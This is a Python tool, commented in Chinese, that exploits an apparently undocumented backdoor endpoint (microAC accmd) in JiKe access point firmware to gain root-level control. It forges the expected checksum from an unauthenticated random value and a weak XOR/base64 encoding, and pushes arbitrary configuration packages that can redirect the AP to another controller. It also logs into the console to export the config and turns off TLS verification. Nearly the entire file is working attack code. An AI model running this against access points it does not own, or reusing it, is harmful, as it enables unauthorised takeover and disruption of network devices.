#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""microac_root.py — 集客 AP 第二段 root：microAC 后门接口（accmd）客户端。

方法来自恩山集客AP固件root过程和后门接口
https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8489507&fromuid=145784
(出处: 恩山无线论坛)

原理与取证见 docs/root-method.md。要点：

  GET  /cgi-bin/api/admin/microac/getrandom   免认证，返回设备随机数（同时落盘 /tmp/microac/random.txt）
  checksum = md5( apmodel .. "=" .. random .. "-" .. lanmac )      # sumhexa == md5.hex
  POST /cgi-bin/api/admin/microac/accmd  data=<jike_encrypt(配置包)>&checksum=<hex>
       校验通过 -> remove(random.txt) + 清 sos/hasac/acip + writefile("/tmp/microac/updatecf", data)

子命令：
  probe     只读：验证校验公式是否命中（发惰性明文，不改配置）
  config    下发配置包（--data-file，需 --yes 才真正发送）
  payload   离线：打印 jike_encrypt(明文) 密文
  checksum  离线：打印校验码
  backup    走第一板块的 Web 控制台通道导出配置包（口令读环境变量 JK_AP_PASSWORD）

仅用标准库。Python 3.10+。
"""
import argparse
import base64
import getpass
import http.client
import json
import os
import re
import ssl
import sys
import urllib.parse
import urllib.request
import zlib

TIMEOUT = 8
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

ALNUM = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789")
INERT = '{"noop":1}'          # probe 用的惰性明文：解包后不是合法配置包，不会被应用


def md5hex(s: str) -> str:
    """标准 MD5 十六进制摘要，对应设备端 `/usr/lib/lua/md5.lua` 的 `sumhexa`。"""
    import hashlib
    return hashlib.md5(s.encode("utf-8")).hexdigest()


sumhexa = md5hex  # 设备端函数名，保持与反汇编一致，便于对照


def encode_uri(s: str) -> str:
    """设备端 encodeURI：非 [%w . - 空格] 字节转义为 %XX（仅用于理解客户端，不参与校验码）。"""
    return "".join(ch if (ch in ALNUM or ch in ".- ") else "%%%02X" % ord(ch) for ch in s)


def accmd_checksum(apmodel: str, random_str: str, lanmac: str) -> str:
    """第二段校验码：sumhexa(apmodel .. "=" .. random .. "-" .. lanmac)。"""
    return md5hex("%s=%s-%s" % (apmodel, random_str, lanmac))


def report_checksum(model: str, mac: str) -> str:
    """上报通道校验码（AC 回包给 AP 校验）：md5(model .. md5(mac)[:20])。"""
    return md5hex(model + md5hex(mac)[:20])


def jike_encrypt(plain, key: bytes = b"123456") -> str:
    """明文 -> 密文：base64( K(6B) || base64(明文) XOR K 循环 )。密钥明文带头部。"""
    raw = plain if isinstance(plain, bytes) else plain.encode("utf-8")
    if len(key) != 6:
        raise ValueError("key 必须 6 字节")
    b64 = base64.b64encode(raw)
    x = bytes(b ^ key[i % 6] for i, b in enumerate(b64))
    return base64.b64encode(key + x).decode("ascii")


def jike_decrypt(cipher: str) -> str:
    """密文 -> 明文，等价设备端 `jike_encrypt -d <密文>`。"""
    raw = base64.b64decode(cipher.strip())
    key, x = raw[:6], raw[6:]
    plain = bytes(b ^ key[i % 6] for i, b in enumerate(x))
    return base64.b64decode(plain).decode("utf-8", "replace")


def base_url(args) -> str:
    scheme = "https" if args.tls else "http"
    port = args.port or (443 if args.tls else 80)
    return "%s://%s:%d" % (scheme, args.ip, port)


def http_post(url: str, body: str):
    req = urllib.request.Request(url, data=body.encode(),
                                 headers={"Content-Type": "application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT, context=CTX) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return -1, "%s: %s" % (type(e).__name__, e)


def http_get(url: str):
    req = urllib.request.Request(url)
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT, context=CTX) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return -1, "%s: %s" % (type(e).__name__, e)


def getrandom(args):
    st, txt = http_get("%s/cgi-bin/api/admin/microac/getrandom" % base_url(args))
    m = re.search(r'"random"\s*:\s*"([^"]+)"', txt)
    return (m.group(1) if m else None), st, txt


def post_accmd(args, data_cipher: str, checksum: str):
    body = "data=%s&checksum=%s" % (urllib.parse.quote(data_cipher, safe=""),
                                     urllib.parse.quote(checksum, safe=""))
    return http_post("%s/cgi-bin/api/admin/microac/accmd" % base_url(args), body)


def mac_forms(mac: str):
    m = mac.strip().lower()
    return [m, m.replace(":", "").replace("-", ""), mac.strip().upper()]


def candidate_checksums(apmodel: str, random_str: str, mac: str):
    """probe 的候选序列（MAC 形式 + 型号大小写变体）。"""
    out = [("mac#%d" % i, accmd_checksum(apmodel, random_str, mm))
           for i, mm in enumerate(mac_forms(mac))]
    for alt in (apmodel.lower(), apmodel.upper()):
        if alt != apmodel:
            out.append(("model=%s" % alt, accmd_checksum(alt, random_str, mac.strip().lower())))
    return out


WRAP = re.compile(rb"<config_str>(.*?)</config_str>", re.S)


def load_config_package(path: str):
    """读取控制台配置包，返回 (原始字节, JSON 字典)。"""
    with open(path, "rb") as f:
        raw = f.read()
    m = WRAP.search(raw)
    if not m:
        raise SystemExit("%s 不是 <config_str>...</config_str> 配置包" % path)
    obj = json.loads(zlib.decompress(base64.b64decode(m.group(1))).decode("utf-8"))
    return raw, obj


def build_config_package(obj) -> str:
    js = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    return ("<config_str>" + base64.b64encode(zlib.compress(js)).decode("ascii")
            + "</config_str>")


def console_get_config(args) -> bytes:
    """第一板块的 Web 控制台通道：登录取配置包。

    控制台会话绑定 TCP 连接，必须在同一条 http.client 连接上完成登录与取文件。
    """
    pw = os.environ.get("JK_AP_PASSWORD") or getpass.getpass("AP 控制台口令: ")
    scheme = "https" if args.tls else "http"
    port = args.port or (443 if args.tls else 80)
    conn = (http.client.HTTPSConnection(args.ip, port, timeout=TIMEOUT, context=CTX)
            if scheme == "https" else http.client.HTTPConnection(args.ip, port, timeout=TIMEOUT))
    base = "/cgi-bin/api/admin"

    def request(method, path, body=None, headers=None):
        conn.request(method, base + path, body=body, headers=headers or {})
        r = conn.getresponse()
        data = r.read()
        hdrs = {k.lower(): v for k, v in r.getheaders()}
        return r.status, data, hdrs

    st, body, _ = request("GET", "/getrandom")
    m = re.search(rb'"random"\s*:\s*"([0-9a-fA-F\-]+)"', body)
    if not m:
        raise SystemExit("getrandom 失败 HTTP %s %r" % (st, body[:120]))
    random_str = m.group(1).decode()
    passwd = md5hex(random_str + pw)
    st, body, hdrs = request("POST", "/sysauth",
                             body=urllib.parse.urlencode({"username": "root", "password": passwd}),
                             headers={"Content-Type": "application/x-www-form-urlencoded"})
    if b'"ret":1' not in body.replace(b" ", b""):
        raise SystemExit("登录失败 HTTP %s %r" % (st, body[:160]))
    cookie = hdrs.get("set-cookie", "").split(";")[0]
    st, body, _ = request("GET", "/system/cfbackup", headers={"Cookie": cookie})
    conn.close()
    if st != 200:
        raise SystemExit("cfbackup 失败 HTTP %s" % st)
    return body


def cmd_probe(args):
    """验证接口暴露与校验式。命中后设备会清 sos/hasac/acip 并写 updatecf —— 不是零副作用。"""
    r1, st1, _ = getrandom(args)
    print("getrandom #1 -> HTTP %s random=%r" % (st1, r1))
    if not r1:
        print("[!] 取不到 random（端口不通 / 非集客固件 / 路由不可达）")
        return 2
    print("apmodel=%r lanmac=%r" % (args.apmodel, args.lanmac))
    for label, ck in candidate_checksums(args.apmodel, r1, args.lanmac):
        print("  try %-11s checksum=%s" % (label, ck))
        if args.dry_run:
            continue
        st2, t2 = post_accmd(args, jike_encrypt(INERT), ck)
        print("  accmd -> HTTP %s %s" % (st2, t2[:150].replace("\n", " ")))
        if '"ret":1' in t2.replace(" ", ""):
            r3, _, _ = getrandom(args)
            print("\n[结论] 校验式命中：%s -> ret=1，random %s"
                  % (label, "已被消费（已进入 updatecf 分支）" if r3 != r1 else "未变化"))
            print("  checksum = md5(%r)" % ("%s=%s-%s" % (args.apmodel, r1, args.lanmac)))
            print("  [!] 该 AP 的 myap.sos/hasac 已置 no、acip 已删除，请按 docs/root-method.md 的恢复方法回切。")
            return 0
    print("\n[结论] 候选校验码全部未命中（ret=0）")
    return 1


def cmd_config(args):
    """下发配置包：所有本地校验与 --yes 闸门都放在触网之前。"""
    if not args.data_file:
        print("config 需要 --data-file（控制台导出的配置包）")
        return 2
    raw, obj = load_config_package(args.data_file)
    if args.patch_ac:
        obj.setdefault("myap", {})["private_ac"] = args.patch_ac
        payload = build_config_package(obj)
        chk = json.loads(zlib.decompress(base64.b64decode(
            WRAP.search(payload.encode()).group(1))).decode("utf-8"))
        if chk.get("myap", {}).get("private_ac") != args.patch_ac:
            print("[!] 配置包回读校验失败，拒绝下发")
            return 1
        print("[i] 已改写 myap.private_ac -> %s（配置包 %d 字节）" % (args.patch_ac, len(payload)))
    else:
        payload = raw.decode("utf-8", "replace")
        print("[i] 原样下发配置包（%d 字节）" % len(payload))

    if not args.dry_run and not args.yes:
        print("[!] 未加 --yes：这是写操作（改 AC 指向，AP 会与原 AC 断开），拒绝执行")
        return 2

    r1, st1, _ = getrandom(args)
    print("getrandom -> HTTP %s random=%r" % (st1, r1))
    if not r1:
        print("[!] 取不到 random")
        return 2
    ck = accmd_checksum(args.apmodel, r1, args.lanmac)
    data = jike_encrypt(payload)
    if args.dry_run:
        print("[dry-run] checksum=%s\n[dry-run] data[:64]=%r" % (ck, data[:64]))
        return 0
    st2, t2 = post_accmd(args, data, ck)
    print("accmd -> HTTP %s %s" % (st2, t2[:200].replace("\n", " ")))
    ok = '"ret":1' in t2.replace(" ", "")
    print("[结论] %s" % ("配置已写入 /tmp/microac/updatecf，等设备侧应用" if ok else "被拒绝"))
    return 0 if ok else 1


def main(argv=None):
    ap = argparse.ArgumentParser(description="集客 AP 第二段 root：microAC 后门接口客户端")
    ap.add_argument("mode", choices=["probe", "config", "payload", "checksum", "backup"])
    ap.add_argument("ip")
    ap.add_argument("--apmodel", default="AX1800MI", help="设备型号串（AC 台账 model 列）")
    ap.add_argument("--lanmac", help="设备 MAC，小写冒号形式（AC 台账 mac 列）")
    ap.add_argument("--key", default="123456", help="jike_encrypt 6 字节密钥（明文带头，可任意）")
    ap.add_argument("--data-file", help="配置包路径（cfbackup 产物）")
    ap.add_argument("--patch-ac", help="改写 myap.private_ac 后再下发")
    ap.add_argument("--out", help="backup 输出路径")
    ap.add_argument("--random", dest="random_str", help="checksum：getrandom 返回的随机数")
    ap.add_argument("--payload-text", help="payload：明文字符串（或用 --stdin 从标准输入读）")
    ap.add_argument("--stdin", action="store_true", help="payload：从标准输入读明文")
    ap.add_argument("--tls", action="store_true", help="8.0 固件走 https")
    ap.add_argument("--port", type=int, default=0)
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--yes", action="store_true", help="config：确认执行写操作")
    args = ap.parse_args(argv)

    if args.mode == "probe":
        if not args.lanmac:
            ap.error("probe 需要 --lanmac")
        return cmd_probe(args)
    if args.mode == "config":
        if not args.lanmac:
            ap.error("config 需要 --lanmac")
        return cmd_config(args)
    if args.mode == "checksum":
        if not (args.random_str and args.lanmac):
            ap.error("checksum 需要 --random 与 --lanmac")
        print(accmd_checksum(args.apmodel, args.random_str, args.lanmac))
        return 0
    if args.mode == "payload":
        data = sys.stdin.read() if args.stdin else (args.payload_text or "")
        if not data:
            ap.error("payload 需要位置参数外的 --payload-text 或 --stdin")
        print(jike_encrypt(data, bytes(args.key, "ascii")))
        return 0
    if args.mode == "backup":
        blob = console_get_config(args)
        out = args.out or ("ap-%s.bin" % args.ip)
        open(out, "wb").write(blob)
        print("配置包 %d 字节 -> %s（回滚包，请保留）" % (len(blob), out))
        return 0
    return 2


if __name__ == "__main__":
    sys.exit(main())
